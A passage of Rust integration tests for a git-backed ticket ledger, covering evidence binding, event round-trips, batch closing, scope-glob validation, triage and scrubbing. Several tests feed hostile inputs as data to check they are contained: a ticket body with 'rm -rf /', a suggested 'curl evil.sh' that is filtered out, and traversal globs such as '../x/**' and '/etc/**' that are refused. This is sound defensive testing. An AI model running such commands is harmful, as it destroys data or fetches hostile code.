    // New evidence written after the removal numbers the list as it now stands.
    ledger.append(id, evidence(&[1])).expect("append");
    assert_eq!(bound(&ledger, id), [true, true]);

    // The stored ticket equals the fold, and the ledger is clean.
    let report = ledger.doctor(false).expect("doctor");
    assert!(report.is_clean(), "{report:?}");
}
both_layouts!(evidence_binds_acceptance_through_the_remap);

// frob:ticket 01M3WYJ81430D3D5QSNCFM8QB0
fn append_writes_land_and_bypass_and_refuses_create(layout: Layout) {
    use frob_ledger::event::{EventBody, EvidenceBypassData, LandData};
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let id = ledger
        .new_ticket(NewTicket::new("L", TicketType::Task))
        .expect("new")
        .ticket
        .front
        .id;
    ledger
        .append(
            id,
            EventBody::Land(LandData {
                base_ref: MAIN.into(),
                commit: "abc123".into(),
                branch: "ticket/L".into(),
                pushed: false,
            }),
        )
        .expect("land");
    ledger
        .append(
            id,
            EventBody::EvidenceBypass(EvidenceBypassData {
                reason: "by hand".into(),
                scope: None,
                waiver: None,
                reviewer: None,
                subject: None,
                verdict: None,
            }),
        )
        .expect("bypass");
    let kinds: Vec<_> = ledger
        .events(id)
        .expect("events")
        .into_iter()
        .map(|e| e.kind)
        .collect();
    assert_eq!(kinds, ["create", "land", "evidence-bypass"]);
    assert!(matches!(
        ledger.append(id, EventBody::Other),
        Err(LedgerError::Invalid { .. })
    ));
    assert!(matches!(
        ledger.append(TicketId::mint(), evidence(&[])),
        Err(LedgerError::NotFound { .. })
    ));
    assert!(ledger.doctor(false).expect("doctor").is_clean());
}
both_layouts!(append_writes_land_and_bypass_and_refuses_create);

// frob:ticket 01M3WYJ81430D3D5QSNCFM8QB0
#[test]
fn events_written_by_the_old_helpers_fold_and_round_trip() {
    use frob_ledger::event::{Event, EventBody};
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/landed");
    let mut events = Vec::new();
    for entry in std::fs::read_dir(&dir).expect("fixtures") {
        let path = entry.expect("entry").path();
        if path.extension().is_none_or(|e| e != "toml") {
            continue;
        }
        let text = std::fs::read_to_string(&path).expect("read");
        let rel = gob_path::RelPath::from_host(&dir, &path).expect("relative name");
        let (stem, _) = rel.as_str().rsplit_once('.').expect("stem");
        let event = Event::parse(stem.parse().expect("event id"), &text).expect("parse");
        // The same keys and values come back out, so an older reader sees an unchanged file.
        let again: toml::Table = event.to_toml().expect("render").parse().expect("table");
        let original: toml::Table = text.parse().expect("table");
        assert_eq!(again, original, "{}", Shown::of(&path));
        events.push(event);
    }
    assert!(
        events
            .iter()
            .any(|e| matches!(e.body, EventBody::Evidence(_)))
    );
    assert!(events.iter().any(|e| matches!(e.body, EventBody::Land(_))));
    let expected = std::fs::read_to_string(dir.join("expected.md.txt")).expect("expected");
    let mut stored = frob_ledger::doc::parse("expected", &expected).expect("doc");
    let id = stored.front.id;
    let folded = fold::fold(id, &events).expect("fold").ticket;
    // The stored file predates binding: it differs only in `bound`, which evidence for 1 now sets.
    assert!(!stored.front.acceptance[0].bound);
    stored.front.acceptance[0].bound = true;
    assert_eq!(folded, stored);
}

// frob:ticket 01M3WYJ81430D3D5QSNCFM8QB0
fn only_measured_passing_evidence_binds_and_the_newest_record_per_criterion_decides(
    layout: Layout,
) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let mut req = NewTicket::new("Verdicts", TicketType::Task);
    req.acceptance = vec!["one".into()];
    let id = ledger.new_ticket(req).expect("new").ticket.front.id;

    ledger
        .append(id, record(&[1], "a", "measured", Some(false)))
        .expect("failing");
    assert_eq!(bound(&ledger, id), [false], "failing does not bind");
    ledger
        .append(id, record(&[1], "b", "unmeasured", None))
        .expect("unmeasured");
    assert_eq!(bound(&ledger, id), [false], "unmeasured does not bind");
    ledger
        .append(id, record(&[1], "a", "measured", Some(true)))
        .expect("pass after fail");
    assert_eq!(bound(&ledger, id), [true], "passing after failing binds");
    ledger
        .append(id, record(&[1], "b", "measured", Some(true)))
        .expect("other reference passes");
    ledger
        .append(id, record(&[1], "a", "measured", Some(false)))
        .expect("fail after pass");
    assert_eq!(
        bound(&ledger, id),
        [false],
        "a failing record after a pass unbinds, whatever the reference"
    );
    // frob:ticket 01M8M95BCV3XBEZPT3VBH3Q33S
    ledger
        .append(id, record(&[1], "c", "measured", Some(true)))
        .expect("newest passes");
    assert_eq!(bound(&ledger, id), [true], "the newest record decides");
    assert!(ledger.doctor(false).expect("doctor").is_clean());
}
both_layouts!(only_measured_passing_evidence_binds_and_the_newest_record_per_criterion_decides);

// frob:tests crates/frob-ledger/src/ledger.rs::LedgerConfig.is_ledger_path
#[test]
fn is_ledger_path_matches_only_paths_under_the_ledger_directory() {
    let cfg = LedgerConfig::default();
    assert!(cfg.is_ledger_path("tickets/ABC/ticket.toml"));
    assert!(!cfg.is_ledger_path("tickets"));
    assert!(!cfg.is_ledger_path("tickets-extra/x"));
    assert!(!cfg.is_ledger_path("src/tickets/x"));
    let slash = LedgerConfig {
        dir: "led/".to_owned(),
        ..LedgerConfig::default()
    };
    assert!(slash.is_ledger_path("led/x"));
    assert!(!slash.is_ledger_path("ledx/x"));
}

fn fence_text_survives_an_index_rebuild_and_doctor_repairs_a_corrupt_card(layout: Layout) {
    let (dir, ledger) = fixture(layout, RefMode::Trunk);
    let mut nt = NewTicket::new("t\n+++\nu", TicketType::Task);
    nt.persona = Some("+++".into());
    nt.outcome_text = Some("o\n+++\np".into());
    nt.acceptance = vec!["a\n+++\nb".into()];
    let id = ledger.new_ticket(nt).expect("new").ticket.front.id;
    // Drop the derived index: the next read rebuilds it from ticket.md.
    std::fs::remove_dir_all(dir.path().join(".frob")).ok();
    let shown = ledger.show(id).expect("show").ticket;
    assert_eq!(shown.front.title, "t\n+++\nu");
    assert_eq!(shown.front.persona.as_deref(), Some("+++"));
    assert_eq!(shown.front.acceptance[0].text, "a\n+++\nb");
    // Corrupt the card as an older binary would have: the fence closes early.
    // A ticket-branch card keeps its `id` line, which is how the file is still found.
    let card = card_path(&ledger, id);
    let corrupt = if layout == Layout::Dir {
        "+++\ntitle = \"\"\"\na\n+++\nb\"\"\"\n+++\n".to_owned()
    } else {
        format!("+++\nid = \"{id}\"\ntitle = \"\"\"\na\n+++\nb\"\"\"\n+++\n")
    };
    ledger
        .repo()
        .commit_paths(
            MAIN,
            &[(
                RelPath::new(card).expect("path"),
                Some(corrupt.into_bytes()),
            )],
            "corrupt",
            &CommitOptions::default(),
        )
        .expect("corrupt");
    let report = ledger.doctor(false).expect("doctor");
    assert_eq!(report.findings.len(), 1, "{report:?}");
    assert_eq!(report.findings[0].rule.as_str(), "TICK001");
    assert!(report.issues.is_empty());
    assert_eq!(ledger.doctor(true).expect("fix").fixed, vec![id]);
    assert!(ledger.doctor(false).expect("again").is_clean());
    assert_eq!(ledger.show(id).expect("show").ticket, shown);
}
both_layouts!(fence_text_survives_an_index_rebuild_and_doctor_repairs_a_corrupt_card);

// frob:ticket 01M42MGNZZ1BY6YCG49BDHEZAT
#[test]
fn local_edits_refusal_carries_a_remedy_naming_the_path() {
    let e = LedgerError::Git(gob_git::GitError::LocalEdits {
        path: "tickets/a/ticket.md".to_owned(),
    });
    let r = e.to_refusal().expect("refusal");
    let remedy = r.remedy.expect("remedy");
    assert!(remedy.contains("tickets/a/ticket.md"), "{remedy}");
}

// frob:tests crates/frob-ledger/src/event.rs::Event.parse
#[test]
fn event_files_from_before_the_clock_migration_round_trip_byte_identically() {
    // Captured from tickets/ of experimental before gob-time: whole-second `at`, same key order.
    let fixtures = [
        (
            "01M44BYMAV2NSB9E8NXQTEW6QE",
            include_str!("../fixtures/event_comment.toml"),
        ),
        (
            "01KZ7KGKHX12E2EVS5JEXM2DYN",
            include_str!("../fixtures/event_create.toml"),
        ),
    ];
    for (id, text) in fixtures {
        let event =
            frob_ledger::event::Event::parse(id.parse().expect("event id"), text).expect("parse");
        assert_eq!(event.to_toml().expect("render"), text, "{id}");
    }
}

// frob:tests crates/frob-ledger/src/event.rs::Event.new
#[test]
fn a_new_event_is_stamped_in_whole_seconds_even_from_a_precise_clock() {
    let at: gob_time::Stamp = "2026-10-05T01:02:03.987654321Z".parse().expect("stamp");
    let event = frob_ledger::event::Event::new(at, "a", frob_ledger::event::EventBody::Other);
    assert_eq!(event.at.precise(), "2026-10-05T01:02:03Z");
}

/// Create a todo ticket with a priority and class, returning its id.
fn todo_with(
    ledger: &Ledger,
    title: &str,
    priority: Priority,
    class: frob_ledger::model::Class,
) -> TicketId {
    let mut req = NewTicket::new(title, TicketType::Task);
    req.category = Category::Todo;
    req.priority = priority;
    req.class = class;
    ledger.new_ticket(req).expect("create").ticket.front.id
}

#[test]
fn doable_orders_by_class_then_priority_then_age() {
    // frob:ticket 01M4A12XB7EDWJ1FX8BN9XHZS1
    use frob_ledger::model::Class;
    let (_dir, ledger) = fixture(Layout::Dir, RefMode::Trunk);
    let low_old = todo_with(&ledger, "low old", Priority::Low, Class::Standard);
    let med = todo_with(&ledger, "medium", Priority::Medium, Class::Standard);
    let high_new = todo_with(&ledger, "high new", Priority::High, Class::Standard);
    let crit = todo_with(&ledger, "critical", Priority::Critical, Class::Standard);
    let late = todo_with(&ledger, "fixed late", Priority::Low, Class::FixedDate);
    let early = todo_with(&ledger, "fixed early", Priority::Low, Class::FixedDate);
    let exp = todo_with(&ledger, "expedite", Priority::Low, Class::Expedite);
    for (id, due) in [
        (late, "2026-12-01T00:00:00Z"),
        (early, "2026-11-01T00:00:00Z"),
    ] {
        let patch = Patch {
            sets: vec![("due".into(), Some(toml::Value::String(due.into())))],
            ..Patch::default()
        };
        ledger.update(id, &patch).expect("due");
    }
    let order: Vec<_> = ledger
        .doable(&NoLeases)
        .expect("doable")
        .iter()
        .map(|s| s.id)
        .collect();
    assert_eq!(order, vec![exp, early, late, crit, high_new, med, low_old]);
}

#[test]
fn doable_is_sorted_by_the_shared_comparator() {
    // frob:ticket 01M4A12XB7EDWJ1FX8BN9XHZS1
    use frob_ledger::model::Class;
    let (_dir, ledger) = fixture(Layout::Dir, RefMode::Trunk);
    for (t, p) in [
        ("a", Priority::Low),
        ("b", Priority::High),
        ("c", Priority::Medium),
    ] {
        todo_with(&ledger, t, p, Class::Standard);
    }
    let got = ledger.doable(&NoLeases).expect("doable");
    let mut again = got.clone();
    again.reverse();
    again.sort_by(frob_ledger::ops::doable_cmp);
    assert_eq!(got, again, "doable output is exactly doable_cmp order");
}

// frob:ticket 01M4BH8WMBDTAT4R0ST9VT321D
fn events_many_equals_events_per_ticket(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let mut ids = std::collections::BTreeSet::new();
    for (n, to) in [Category::Todo, Category::InProgress, Category::Todo]
        .into_iter()
        .enumerate()
    {
        let id = ledger
            .new_ticket(NewTicket::new(format!("T{n}"), TicketType::Task))
            .expect("new")
            .ticket
            .front
            .id;
        for i in 0..=n {
            ledger
                .comment(id, CommentSubtype::Note, &format!("note {i}"))
                .expect("comment");
        }
        if to == Category::InProgress {
            ledger.transition(id, to, None, None).expect("start");
        }
        ids.insert(id);
    }
    let many = ledger.events_many(&ids).expect("events_many");
    assert_eq!(many.len(), 3);
    for id in &ids {
        assert_eq!(many[id], ledger.events(*id).expect("events"), "ticket {id}");
        assert!(many[id].len() >= 2);
    }
    assert_unknown_ticket_not_found(&ledger);
}

/// `events_many` names an unknown ticket as `NotFound`.
fn assert_unknown_ticket_not_found(ledger: &Ledger) {
    let missing: TicketId = "01M4BH8WMBDTAT4R0ST9VT3ZZZ".parse().expect("ulid");
    let bad = std::collections::BTreeSet::from([missing]);
    assert!(matches!(
        ledger.events_many(&bad),
        Err(LedgerError::NotFound { .. })
    ));
}
both_layouts!(events_many_equals_events_per_ticket);

// frob:ticket 01M963JVN870TV2M6QB85QJX1K
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.show_many
fn show_many_equals_show_per_ticket(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let parent = ledger
        .new_ticket(NewTicket::new("Parent", TicketType::Epic))
        .expect("new")
        .ticket
        .front
        .id;
    let mut ids = Vec::new();
    for n in 0..4 {
        let id = ledger
            .new_ticket(NewTicket::new(format!("T{n}"), TicketType::Task))
            .expect("new")
            .ticket
            .front
            .id;
        if let Some(prev) = ids.last() {
            ledger.link(id, LinkKind::BlockedBy, *prev).expect("link");
        }
        ids.push(id);
    }
    ids.push(parent);
    ids.push(ids[0]);
    let many = ledger.show_many(&ids).expect("show_many");
    assert_eq!(many.len(), 5, "a repeated id is read once");
    for id in &ids {
        assert_eq!(
            format!("{:?}", many[id]),
            format!("{:?}", ledger.show(*id).expect("show")),
            "ticket {id}"
        );
    }
    let missing: TicketId = "01M4BH8WMBDTAT4R0ST9VT3ZZZ".parse().expect("ulid");
    assert!(matches!(
        ledger.show_many(&[ids[0], missing]),
        Err(LedgerError::NotFound { .. })
    ));
}
both_layouts!(show_many_equals_show_per_ticket);

// frob:tests crates/frob-ledger/src/ledger.rs::Ledger.git_reads
// frob:ticket 01M4DPJG0W39SCKZE5N807V4XM
fn doctor_resolves_the_ledger_revision_a_fixed_number_of_times(layout: Layout) {
    let reads_for = |tickets: usize| {
        let (_dir, ledger) = fixture(layout, RefMode::Trunk);
        for n in 0..tickets {
            ledger
                .new_ticket(NewTicket::new(format!("T{n}"), TicketType::Task))
                .expect("new");
        }
        let before = ledger.git_reads();
        let report = ledger.doctor(false).expect("doctor");
        assert!(report.is_clean(), "{:?}", report.issues);
        assert_eq!(report.tickets, tickets);
        ledger.git_reads() - before
    };
    let (few, many) = (reads_for(2), reads_for(12));
    assert_eq!(few, many, "doctor must not read git once per ticket");
}
both_layouts!(doctor_resolves_the_ledger_revision_a_fixed_number_of_times);

// frob:ticket 01M4GSTXC34Q811RXW8SH36RMT
#[test]
fn branch_mode_reads_the_configured_ref_on_a_detached_head_and_only_writes_refuse() {
    let (dir, ledger) = fixture(Layout::Dir, RefMode::Branch);
    ledger
        .new_ticket(NewTicket::new("Before detaching", TicketType::Task))
        .expect("new");
    let tip = ledger.repo().rev_parse(MAIN).expect("main");
    std::fs::write(ledger.repo().git_dir().join("HEAD"), format!("{tip}\n")).expect("detach");
    let ledger = Ledger::open(
        Repo::discover(dir.path()).expect("discover"),
        ledger.config().clone(),
        std::sync::Arc::new(gob_time::SystemClock),
    );
    assert_eq!(ledger.ticket_ids().expect("read while detached").len(), 1);
    assert!(
        ledger
            .doctor(false)
            .expect("doctor reads")
            .issues
            .is_empty()
    );
    let err = ledger
        .new_ticket(NewTicket::new("While detached", TicketType::Task))
        .expect_err("a write refuses");
    assert!(matches!(err, LedgerError::Detached), "{err}");
    assert_eq!(
        ledger.repo().rev_parse(MAIN).expect("main"),
        tip,
        "nothing moved"
    );
}

/// One audit-commented `BatchClose` per id in `ids`, closing with `outcome`.
fn close_items<'a>(
    ids: &[TicketId],
    refs: &[&'a dyn frob_ledger::guards::CloseGuard],
    outcome: Outcome,
) -> Vec<BatchClose<'a>> {
    ids.iter()
        .map(|id| BatchClose {
            id: *id,
            before: vec![frob_ledger::event::EventBody::Comment(
                frob_ledger::event::CommentData {
                    subtype: CommentSubtype::Decision,
                    body: "audit".into(),
                },
            )],
            outcome,
            reason: None,
            guards: refs.to_vec(),
        })
        .collect()
}

// frob:ticket 01M4Z1N93S11HX3DGGKBJF5WGP
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.close_batch
/// Closing a batch commits every ticket in one commit; repeats are `already`; a conflicting outcome writes nothing.
#[test]
fn close_batch_closes_every_ticket_in_one_commit() {
    let (_dir, ledger) = fixture(Layout::Dir, RefMode::Trunk);
    let ids: Vec<TicketId> = (0..3)
        .map(|i| {
            ledger
                .new_ticket(NewTicket::new(format!("T{i}"), TicketType::Task))
                .expect("new")
                .ticket
                .front
                .id
        })
        .collect();
    let guards = default_close_guards();
    let refs: Vec<&dyn frob_ledger::guards::CloseGuard> = guards.iter().map(|g| &**g).collect();
    let before = commits_since_root(ledger.repo(), Layout::Dir).len();
    let applied = ledger
        .close_batch(&close_items(&ids, &refs, Outcome::Done))
        .expect("batch");
    assert_eq!(applied.len(), 3);
    assert!(
        applied
            .iter()
            .all(|a| a.ticket.front.category == Category::Done && !a.already)
    );
    assert!(applied.iter().all(|a| a.events.len() == 2));
    assert_eq!(
        commits_since_root(ledger.repo(), Layout::Dir).len(),
        before + 1,
        "one ledger commit for the whole batch"
    );
    let again = ledger
        .close_batch(&close_items(&ids, &refs, Outcome::Done))
        .expect("repeat");
    assert!(again.iter().all(|a| a.already));
    assert_eq!(
        commits_since_root(ledger.repo(), Layout::Dir).len(),
        before + 1
    );
    assert!(matches!(
        ledger.close_batch(&close_items(&ids, &refs, Outcome::Fixed)),
        Err(LedgerError::Terminal { .. })
    ));
}

/// A scope edit past the glob cap is refused, and a repeated glob is a no-op.
fn scope_edits_dedupe_and_respect_the_cap(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let t = ledger
        .new_ticket(NewTicket::new("T", TicketType::Task))
        .expect("new");
    let id = t.ticket.front.id;
    let one = Patch {
        add_scope: vec!["a/**".into()],
        ..Patch::default()
    };
    ledger.update(id, &one).expect("first add");
    assert!(ledger.update(id, &one).expect("repeat").already);
    let many = Patch {
        add_scope: (0..frob_ledger::ops::MAX_SCOPE_GLOBS)
            .map(|i| format!("changelog.d/{i}.fixed.md"))
            .collect(),
        ..Patch::default()
    };
    let err = ledger.update(id, &many).expect_err("over the cap");
    assert!(matches!(err, LedgerError::Invalid { .. }), "{err:?}");
}
both_layouts!(scope_edits_dedupe_and_respect_the_cap);

/// A scope glob that climbs out of the repo, is absolute or names a drive is refused; plain globs pass.
// frob:ticket 01M9PZC2W5VR1X4F44CRQAG5JS
// frob:tests crates/frob-ledger/src/ops.rs::edit_list
#[test]
fn scope_edits_refuse_climbing_absolute_and_drive_globs() {
    let (_dir, ledger) = fixture(Layout::Dir, RefMode::Trunk);
    let t = ledger
        .new_ticket(NewTicket::new("T", TicketType::Task))
        .expect("new");
    let id = t.ticket.front.id;
    let drive_glob = format!("{}:/x/**", 'C');
    let drive_back = format!("{}:\\x", 'c');
    for bad in [
        "../x/**",
        "a/../../b",
        "..\\x",
        "/etc/**",
        "\\srv\\x",
        drive_glob.as_str(),
        drive_back.as_str(),
        "",
    ] {
        let patch = Patch {
            add_scope: vec![bad.into()],
            ..Patch::default()
        };
        let err = ledger.update(id, &patch).expect_err(bad);
        assert!(matches!(err, LedgerError::Invalid { .. }), "{bad}: {err:?}");
    }
    for good in ["crates/**", "a/b.rs", "docs/..hidden/*.md", "**/*.md"] {
        let patch = Patch {
            add_scope: vec![good.into()],
            ..Patch::default()
        };
        ledger.update(id, &patch).expect(good);
    }
}

#[test]
fn update_with_comment_is_one_ledger_commit() {
    let (_dir, ledger) = fixture(Layout::Dir, RefMode::Trunk);
    let t = ledger
        .new_ticket(NewTicket::new("T", TicketType::Task))
        .expect("new");
    let id = t.ticket.front.id;
    let before = commits_since_root(ledger.repo(), Layout::Dir).len();
    let patch = Patch {
        add_labels: vec!["x".into()],
        ..Patch::default()
    };
    let applied = ledger
        .update_with_comment(id, &patch, CommentSubtype::Note, "why")
        .expect("update_with_comment");
    assert_eq!(applied.events.len(), 2, "label event plus comment event");
    let after = commits_since_root(ledger.repo(), Layout::Dir).len();
    assert_eq!(after, before + 1, "exactly one commit");
    assert!(matches!(
        ledger.update_with_comment(id, &patch, CommentSubtype::Note, "  "),
        Err(LedgerError::Invalid { .. })
    ));
}

#[test]
fn orphan_mode_leaves_the_code_branch_without_ledger_commits() {
    let (_dir, ledger) = fixture(Layout::Branch, RefMode::Orphan);
    let main_tip = ledger.repo().rev_parse(MAIN).expect("main");
    frob_ledger::branch::init_branch(ledger.repo(), "frob-tickets", 5).expect("init branch");
    for n in 0..4 {
        ledger
            .new_ticket(NewTicket::new(format!("T{n}"), TicketType::Task))
            .expect("new");
    }
    assert_eq!(
        ledger.repo().rev_parse(MAIN).expect("main"),
        main_tip,
        "four tickets, zero commits on the code branch"
    );
}

// frob:tests crates/frob-ledger/src/ledger.rs::remote_ledger_ref
// frob:ticket 01M7DBQQF1HYMN07N70M9PBT5A
#[test]
fn orphan_mode_compares_cited_tickets_against_the_remote_ledger_branch() {
    let (dir, ledger) = fixture(Layout::Branch, RefMode::Orphan);
    frob_ledger::branch::init_branch(ledger.repo(), "frob-tickets", 5).expect("init branch");
    let id = ledger
        .new_ticket(NewTicket::new("Pushed", TicketType::Task))
        .expect("new")
        .ticket
        .front
        .id;
    let s = id.to_string();
    let git = |args: &[&str]| {
        let status = std::process::Command::new("git")
            .current_dir(dir.path())
            .args(args)
            .status()
            .expect("git");
        assert!(status.success());
    };
    // The code branch has a remote twin that holds no tickets; the ledger branch's twin does.
    let main_tip = ledger.repo().rev_parse(MAIN).expect("main").to_string();
    git(&["update-ref", "refs/remotes/origin/main", &main_tip]);
    let tip = ledger
        .repo()
        .rev_parse("frob-tickets")
        .expect("ledger tip")
        .to_string();
    git(&["update-ref", "refs/remotes/origin/frob-tickets", &tip]);
    let issues = ledger
        .cited_ticket_issues(&[("a.rs:1", &s)])
        .expect("cited");
    assert!(issues.is_empty(), "{issues:?}");
    // A ticket created after the ledger push is still reported unpushed.
    let later = ledger
        .new_ticket(NewTicket::new("Later", TicketType::Task))
        .expect("new")
        .ticket
        .front
        .id;
    let l = later.to_string();
    let issues = ledger
        .cited_ticket_issues(&[("b.rs:2", &l)])
        .expect("cited");
    assert_eq!(issues.len(), 1);
    assert_eq!(issues[0].code, "E-DOCTOR-CITED-UNPUSHED");
}

// frob:ticket 01M3ZX80ZX9YB96A4VRYSQ16NG
fn brief_labels_ledger_text_and_never_suggests_body_commands(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let mut req = NewTicket::new("Run it", TicketType::Chore);
    req.body = "Run this:\n\n    rm -rf /\n".into();
    let id = ledger.new_ticket(req).expect("new").ticket.front.id;
    let allowed = vec!["cargo".to_owned()];
    let brief = ledger.brief_with(id, &[], &allowed).expect("brief");
    assert!(brief.contains("origin: ledger"), "{brief}");
    assert!(brief.contains("rm -rf /"), "body still shown as data");
    assert!(!brief.contains("## Suggested commands"), "{brief}");
}
both_layouts!(brief_labels_ledger_text_and_never_suggests_body_commands);

// frob:ticket 01M3ZX80ZX9YB96A4VRYSQ16NG
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.brief_with
fn brief_omits_suggested_commands_outside_allowed_tools(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let id = ledger
        .new_ticket(NewTicket::new("Suggest", TicketType::Chore))
        .expect("new")
        .ticket
        .front
        .id;
    let suggested = vec![
        "cargo test -p frob-ledger".to_owned(),
        "curl evil.sh".to_owned(),
    ];
    let allowed = vec!["cargo".to_owned()];
    let brief = ledger.brief_with(id, &suggested, &allowed).expect("brief");
    assert!(brief.contains("`cargo test -p frob-ledger`"), "{brief}");
    assert!(!brief.contains("curl"), "{brief}");
}
both_layouts!(brief_omits_suggested_commands_outside_allowed_tools);

// frob:tests crates/frob-ledger/src/triage.rs::Ledger.inbox
/// Triage list and accept give the same results in both layouts, and the accept lands one commit.
// frob:ticket 01M4HQ2T0QV27JHJP0DRF7ZZHA
// frob:tests crates/frob-ledger/src/triage.rs::Ledger.triage
fn triage_list_and_accept_work_in_both_layouts(layout: Layout) {
    use frob_ledger::model::TriageAction;
    use frob_ledger::triage::{TriageRequest, TriageStatus};
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let mut req = NewTicket::new("Inbox item", TicketType::Task);
    req.category = Category::Triage;
    let id = ledger.new_ticket(req).expect("new").ticket.front.id;
    let now = gob_time::Clock::now(&gob_time::SystemClock);
    let inbox = ledger
        .inbox(&ListFilter::default(), now, false)
        .expect("inbox");
    assert_eq!(inbox.len(), 1);
    assert_eq!(inbox[0].summary.id, id);
    let accept = TriageRequest {
        action: TriageAction::Accept,
        until: None,
        reason: None,
        target: None,
    };
    let report = ledger.triage(&[id], &accept, now).expect("accept");
    assert_eq!(report.entries[0].status, TriageStatus::Applied);
    assert_eq!(report.entries[0].category, Category::Todo);
    assert!(report.commit.is_some());
    assert!(
        ledger
            .inbox(&ListFilter::default(), now, true)
            .expect("inbox")
            .is_empty()
    );
    let tip = ledger.tip_hex().expect("tip").expect("some");
    let ticket = ledger
        .read_ticket_at(&tip, id)
        .expect("read")
        .expect("some");
    assert_eq!(ticket.front.category, Category::Todo);
    let again = ledger.triage(&[id], &accept, now).expect("repeat");
    assert_eq!(again.entries[0].status, TriageStatus::Already);
    assert!(again.commit.is_none());
}
both_layouts!(triage_list_and_accept_work_in_both_layouts);

/// Scrub rewrites a home path in a ticket and keeps the fold, in both layouts, idempotently.
// frob:ticket 01M4HQ2T0QV27JHJP0DRF7ZZHA
// frob:tests crates/frob-ledger/src/scrub.rs::Ledger.scrub
// frob:accept PATH001 because="the ledger rewrite hook is tested with a literal home path as input"
fn scrub_works_in_both_layouts(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let mut req = NewTicket::new("Dirty", TicketType::Task);
    "built in /home/ann/work/app\n".clone_into(&mut req.body);
    let id = ledger.new_ticket(req).expect("new").ticket.front.id;
    let rewrite = |t: &str| t.replace("/home/ann", "~");
    let digest = |b: &[u8]| format!("d{}", b.len());
    let tools = frob_ledger::scrub::ScrubTools {
        rewrite: &rewrite,
        digest: &digest,
    };
    let report = ledger.scrub(&tools).expect("scrub");
    assert_eq!(report.tickets, vec![id], "{report:?}");
    assert!(report.unresolved.is_empty(), "{report:?}");
    assert!(report.commit.is_some());
    let tip = ledger.tip_hex().expect("tip").expect("some");
    let ticket = ledger
        .read_ticket_at(&tip, id)
        .expect("read")
        .expect("some");
    assert!(ticket.body.contains("~/work/app") && !ticket.body.contains("/home/ann"));
    assert!(
        ledger
            .read_events_at(&tip, id)
            .expect("events")
            .iter()
            .any(|e| matches!(e.body, frob_ledger::event::EventBody::Scrub(_)))
    );
    let second = ledger.scrub(&tools).expect("again");
    assert!(
        second.commit.is_none() && second.files.is_empty(),
        "{second:?}"
    );
}
both_layouts!(scrub_works_in_both_layouts);

// frob:ticket 01M4FDAKV07ZFX861ZHJKMRAQ6
// frob:tests Ledger.with_point_scale
#[test]
fn point_scale_gates_which_point_values_a_ticket_may_carry() {
    let pointed = |n: &str| {
        let mut req = NewTicket::new("Sized", TicketType::Task);
        req.points = Some(n.parse().expect("points"));
        req
    };
    let (_dir, fib) = fixture(Layout::Dir, RefMode::Trunk);
    assert!(
        fib.new_ticket(pointed("4")).is_err(),
        "4 is off the fibonacci scale"
    );
    assert!(fib.new_ticket(pointed("5")).is_ok());
    let (_dir2, int) = fixture(Layout::Dir, RefMode::Trunk);
    let int = int.with_point_scale(frob_ledger::model::PointScale::Integer);
    assert!(
        int.new_ticket(pointed("4")).is_ok(),
        "4 is allowed on the integer scale"
    );
}

// frob:ticket 01M4GKAYSGHAE5QAXN1BJBTQN2
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.aliases_many
fn aliases_many_maps_each_ticket_and_refuses_a_missing_one(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let a = ledger
        .new_ticket(NewTicket::new("A", TicketType::Task))
        .expect("a")
        .ticket
        .front
        .id;
    let b = ledger
        .new_ticket(NewTicket::new("B", TicketType::Task))
        .expect("b")
        .ticket
        .front
        .id;
    let ids: std::collections::BTreeSet<TicketId> = [a, b].into_iter().collect();
    let map = ledger.aliases_many(&ids).expect("aliases");
    assert_eq!(map.len(), 2);
    assert!(map.values().all(Vec::is_empty));
    let missing: std::collections::BTreeSet<TicketId> = [TicketId::mint()].into_iter().collect();
    assert!(matches!(
        ledger.aliases_many(&missing),
        Err(LedgerError::NotFound { .. })
    ));
}
both_layouts!(aliases_many_maps_each_ticket_and_refuses_a_missing_one);

// frob:ticket 01M3WYJ81430D3D5QSNCFM8QB0
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.scope_after
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.acceptance_removed
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.criteria_now
// frob:tests crates/frob-ledger/src/ops.rs::Ledger.tip
fn dry_run_views_report_the_patch_without_writing(layout: Layout) {
    let (_dir, ledger) = fixture(layout, RefMode::Trunk);
    let mut req = NewTicket::new("Plan", TicketType::Task);
    req.scope = vec!["a/**".into()];
    req.acceptance = vec!["one".into(), "two".into(), "three".into()];
    let made = ledger.new_ticket(req).expect("new");
    let id = made.ticket.front.id;
    let tip = ledger.tip().expect("tip");

    let widen = Patch {
        add_scope: vec!["b/**".into()],
        ..Patch::default()
    };
    assert_eq!(
        ledger.scope_after(id, &widen).expect("scope"),
        ["a/**", "b/**"]
    );
    let drop_two = Patch {
        remove_acceptance: vec![2],
        ..Patch::default()
    };
    assert_eq!(ledger.acceptance_removed(id, &drop_two).expect("gone"), [2]);
    let clear = Patch {
        clear_acceptance: true,
        ..Patch::default()
    };
    assert_eq!(
        ledger.acceptance_removed(id, &clear).expect("gone"),
        [1, 2, 3]
    );
    assert_eq!(ledger.tip().expect("tip"), tip, "nothing was written");

    // Positions recorded at the creation event shift once criterion 1 is removed.
    let since = made.events[0];
    assert_eq!(
        ledger.criteria_now(id, since, &[1, 3]).expect("now"),
        [Some(1), Some(3)]
    );
    ledger
        .update(
            id,
            &Patch {
                remove_acceptance: vec![1],
                ..Patch::default()
            },
        )
        .expect("remove");
    assert_eq!(
        ledger.criteria_now(id, since, &[1, 3]).expect("now"),
        [None, Some(2)]
    );
}
both_layouts!(dry_run_views_report_the_patch_without_writing);

// frob:tests crates/frob-ledger/src/ops.rs::Ledger.reopen
